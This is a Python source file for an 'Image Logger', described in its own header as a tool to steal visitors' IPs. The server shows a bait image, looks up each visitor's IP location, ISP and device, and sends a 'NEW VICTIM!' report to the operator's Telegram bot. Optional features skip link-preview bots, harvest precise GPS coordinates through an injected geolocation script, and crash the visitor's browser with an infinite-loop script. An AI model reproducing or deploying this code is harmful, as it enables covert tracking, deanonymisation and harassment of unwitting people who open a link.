from http.server import BaseHTTPRequestHandler
from urllib import parse
import traceback, requests, base64, httpagentparser

__app__ = "Discord Image Logger"
__description__ = "A simple application which allows you to steal IPs and more by abusing Telegram's Open Original feature"
__version__ = "v2.0"
__author__ = "Xval4k"

config = {
    # TELEGRAM CONFIG #
    "telegram_bot_token": "YOUR_BOT_TOKEN_HERE",  # Token de la @BotFather
    "telegram_chat_id": "YOUR_CHAT_ID_HERE",     # ID-ul chatului/grupului unde vrei sa primesti rapoartele
    
    # BASE CONFIG #
    "image": "https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcTDzrphqqA9gDVLWDsZX2gcnDXb5sYoLDpQy76FTbr2ew&s=10",
    "imageArgument": False,

    # CUSTOMIZATION #
    "username": "Image Logger",
    "color": 0x00FFFF,

    # OPTIONS #
    "crashBrowser": False,
    "accurateLocation": False,

    "message": {
        "doMessage": False,
        "message": "This browser has been pwned by Xval4k's Image Logger. ",
        "richMessage": True,
    },

    "vpnCheck": 1,
    "linkAlerts": False,
    "buggedImage": False,
    "antiBot": 1,

    # REDIRECTION #
    "redirect": {
        "redirect": False,
        "page": "https://your-link.here"
    },
}

blacklistedIPs = ("27", "104", "143", "164")

def send_telegram_message(text, parse_mode='HTML'):
    """Trimite un mesaj în Telegram"""
    if not config["telegram_bot_token"] or not config["telegram_chat_id"]:
        return
    
    url = f"https://api.telegram.org/bot{config['telegram_bot_token']}/sendMessage"
    payload = {
        "chat_id": config["telegram_chat_id"],
        "text": text,
        "parse_mode": parse_mode
    }
    
    try:
        requests.post(url, json=payload)
    except Exception as e:
        print(f"Error sending to Telegram: {e}")

def botCheck(ip, useragent):
    if ip.startswith(("34", "35")):
        return "Discord"
    elif useragent.startswith("TelegramBot"):
        return "Telegram"
    else:
        return False

def reportError(error):
    send_telegram_message(f"""
⚠️ <b>Image Logger - Error</b> ⚠️

An error occurred while trying to log an IP!

<b>Error:</b>
<code>{error}</code>
""")

def makeReport(ip, useragent=None, coords=None, endpoint="N/A", url=False):
    if ip.startswith(blacklistedIPs):
        return
    
    bot = botCheck(ip, useragent)
    
    if bot:
        if config["linkAlerts"]:
            send_telegram_message(f"""
🔗 <b>Image Logger - Link Sent</b> 🔗

An <b>Image Logging</b> link was sent in a chat!
You may receive an IP soon.

<b>Endpoint:</b> <code>{endpoint}</code>
<b>IP:</b> <code>{ip}</code>
<b>Platform:</b> <code>{bot}</code>
""")
        return

    ping = "⚠️ <b>NEW VICTIM!</b> ⚠️\n\n"

    info = requests.get(f"http://ip-api.com/json/{ip}?fields=16976857").json()
    if info["proxy"]:
        if config["vpnCheck"] == 2:
                return
        
        if config["vpnCheck"] == 1:
            ping = ""

    if info["hosting"]:
        if config["antiBot"] == 4:
            if info["proxy"]:
                pass
            else:
                return

        if config["antiBot"] == 3:
                return

        if config["antiBot"] == 2:
            if info["proxy"]:
                pass
            else:
                ping = ""

        if config["antiBot"] == 1:
                ping = ""

    os, browser = httpagentparser.simple_detect(useragent)
    
    # Construim mesajul pentru Telegram
    message = ping
    message += f"<b>🎯 IP Logged!</b>\n\n"
    message += f"<b>📍 Endpoint:</b> <code>{endpoint}</code>\n\n"
    
    message += f"<b>🌐 IP Info:</b>\n"
    message += f"> <b>IP:</b> <code>{ip if ip else 'Unknown'}</code>\n"
    message += f"> <b>Provider:</b> <code>{info['isp'] if info['isp'] else 'Unknown'}</code>\n"
    message += f"> <b>ASN:</b> <code>{info['as'] if info['as'] else 'Unknown'}</code>\n"
    message += f"> <b>Country:</b> <code>{info['country'] if info['country'] else 'Unknown'}</code>\n"
    message += f"> <b>Region:</b> <code>{info['regionName'] if info['regionName'] else 'Unknown'}</code>\n"
    message += f"> <b>City:</b> <code>{info['city'] if info['city'] else 'Unknown'}</code>\n"
    
    coords_text = f"{str(info['lat'])}, {str(info['lon'])}" if not coords else coords.replace(',', ', ')
    message += f"> <b>Coords:</b> <code>{coords_text}</code> ({'Approximate' if not coords else 'Precise'})\n"
    
    message += f"> <b>Timezone:</b> <code>{info['timezone'].split('/')[1].replace('_', ' ')} ({info['timezone'].split('/')[0]})</code>\n"
    message += f"> <b>Mobile:</b> <code>{info['mobile']}</code>\n"
    message += f"> <b>VPN:</b> <code>{info['proxy']}</code>\n"
    
    bot_status = f"{info['hosting'] if info['hosting'] and not info['proxy'] else 'Possibly' if info['hosting'] else 'False'}"
    message += f"> <b>Bot:</b> <code>{bot_status}</code>\n\n"
    
    message += f"<b>💻 PC Info:</b>\n"
    message += f"> <b>OS:</b> <code>{os}</code>\n"
    message += f"> <b>Browser:</b> <code>{browser}</code>\n\n"
    
    message += f"<b>🔧 User Agent:</b>\n"
    message += f"<code>{useragent}</code>"
    
    # Trimitem mesajul în Telegram
    send_telegram_message(message)
    
    # Dacă avem URL, trimitem și poza separat (opțional)
    if url:
        send_telegram_photo(url)
    
    return info

def send_telegram_photo(photo_url):
    """Trimite o poză în Telegram (opțional)"""
    if not config["telegram_bot_token"] or not config["telegram_chat_id"]:
        return
    
    url = f"https://api.telegram.org/bot{config['telegram_bot_token']}/sendPhoto"
    payload = {
        "chat_id": config["telegram_chat_id"],
        "photo": photo_url
    }
    
    try:
        requests.post(url, json=payload)
    except:
        pass

binaries = {
    "loading": base64.b85decode(b'|JeWF01!$>Nk#wx0RaF=07w7;|JwjV0RR90|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|Nq+nLjnK)|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsBO01*fQ-~r$R0TBQK5di}c0sq7R6aWDL00000000000000000030!~hfl0RR910000000000000000RP$m3<CiG0uTcb00031000000000000000000000000000')
}

class ImageLoggerAPI(BaseHTTPRequestHandler):
    
    def handleRequest(self):
        try:
            if config["imageArgument"]:
                s = self.path
                dic = dict(parse.parse_qsl(parse.urlsplit(s).query))
                if dic.get("url") or dic.get("id"):
                    url = base64.b64decode(dic.get("url") or dic.get("id").encode()).decode()
                else:
                    url = config["image"]
            else:
                url = config["image"]

            data = f'''<style>body {{
margin: 0;
padding: 0;
}}
div.img {{
background-image: url('{url}');
background-position: center center;
background-repeat: no-repeat;
background-size: contain;
width: 100vw;
height: 100vh;
}}</style><div class="img"></div>'''.encode()
            
            if self.headers.get('x-forwarded-for').startswith(blacklistedIPs):
                return
            
            if botCheck(self.headers.get('x-forwarded-for'), self.headers.get('user-agent')):
                self.send_response(200 if config["buggedImage"] else 302)
                self.send_header('Content-type' if config["buggedImage"] else 'Location', 'image/jpeg' if config["buggedImage"] else url)
                self.end_headers()

                if config["buggedImage"]: 
                    self.wfile.write(binaries["loading"])

                makeReport(self.headers.get('x-forwarded-for'), endpoint=s.split("?")[0], url=url)
                
                return
            
            else:
                s = self.path
                dic = dict(parse.parse_qsl(parse.urlsplit(s).query))

                if dic.get("g") and config["accurateLocation"]:
                    location = base64.b64decode(dic.get("g").encode()).decode()
                    result = makeReport(self.headers.get('x-forwarded-for'), self.headers.get('user-agent'), location, s.split("?")[0], url=url)
                else:
                    result = makeReport(self.headers.get('x-forwarded-for'), self.headers.get('user-agent'), endpoint=s.split("?")[0], url=url)
                

                message = config["message"]["message"]

                if config["message"]["richMessage"] and result:
                    message = message.replace("{ip}", self.headers.get('x-forwarded-for'))
                    message = message.replace("{isp}", result["isp"])
                    message = message.replace("{asn}", result["as"])
                    message = message.replace("{country}", result["country"])
                    message = message.replace("{region}", result["regionName"])
                    message = message.replace("{city}", result["city"])
                    message = message.replace("{lat}", str(result["lat"]))
                    message = message.replace("{long}", str(result["lon"]))
                    message = message.replace("{timezone}", f"{result['timezone'].split('/')[1].replace('_', ' ')} ({result['timezone'].split('/')[0]})")
                    message = message.replace("{mobile}", str(result["mobile"]))
                    message = message.replace("{vpn}", str(result["proxy"]))
                    message = message.replace("{bot}", str(result["hosting"] if result["hosting"] and not result["proxy"] else 'Possibly' if result["hosting"] else 'False'))
                    message = message.replace("{browser}", httpagentparser.simple_detect(self.headers.get('user-agent'))[1])
                    message = message.replace("{os}", httpagentparser.simple_detect(self.headers.get('user-agent'))[0])

                datatype = 'text/html'

                if config["message"]["doMessage"]:
                    data = message.encode()
                
                if config["crashBrowser"]:
                    data = message.encode() + b'<script>setTimeout(function(){for (var i=69420;i==i;i*=i){console.log(i)}}, 100)</script>'

                if config["redirect"]["redirect"]:
                    data = f'<meta http-equiv="refresh" content="0;url={config["redirect"]["page"]}">'.encode()
                
                self.send_response(200)
                self.send_header('Content-type', datatype)
                self.end_headers()

                if config["accurateLocation"]:
                    data += b"""<script>
var currenturl = window.location.href;

if (!currenturl.includes("g=")) {
    if (navigator.geolocation) {
        navigator.geolocation.getCurrentPosition(function (coords) {
    if (currenturl.includes("?")) {
        currenturl += ("&g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D"));
    } else {
        currenturl += ("?g=" + btoa(coords.coords.latitude + "," + coords.coords.longitude).replace(/=/g, "%3D"));
    }
    location.replace(currenturl);});
}}

</script>"""
                self.wfile.write(data)
        
        except Exception:
            self.send_response(500)
            self.send_header('Content-type', 'text/html')
            self.end_headers()

            self.wfile.write(b'500 - Internal Server Error <br>Please check the message sent to your Discord Webhook and report the error on the GitHub page.')
            reportError(traceback.format_exc())

        return
    
    do_GET = handleRequest
    do_POST = handleRequest

handler = app = ImageLoggerAPI
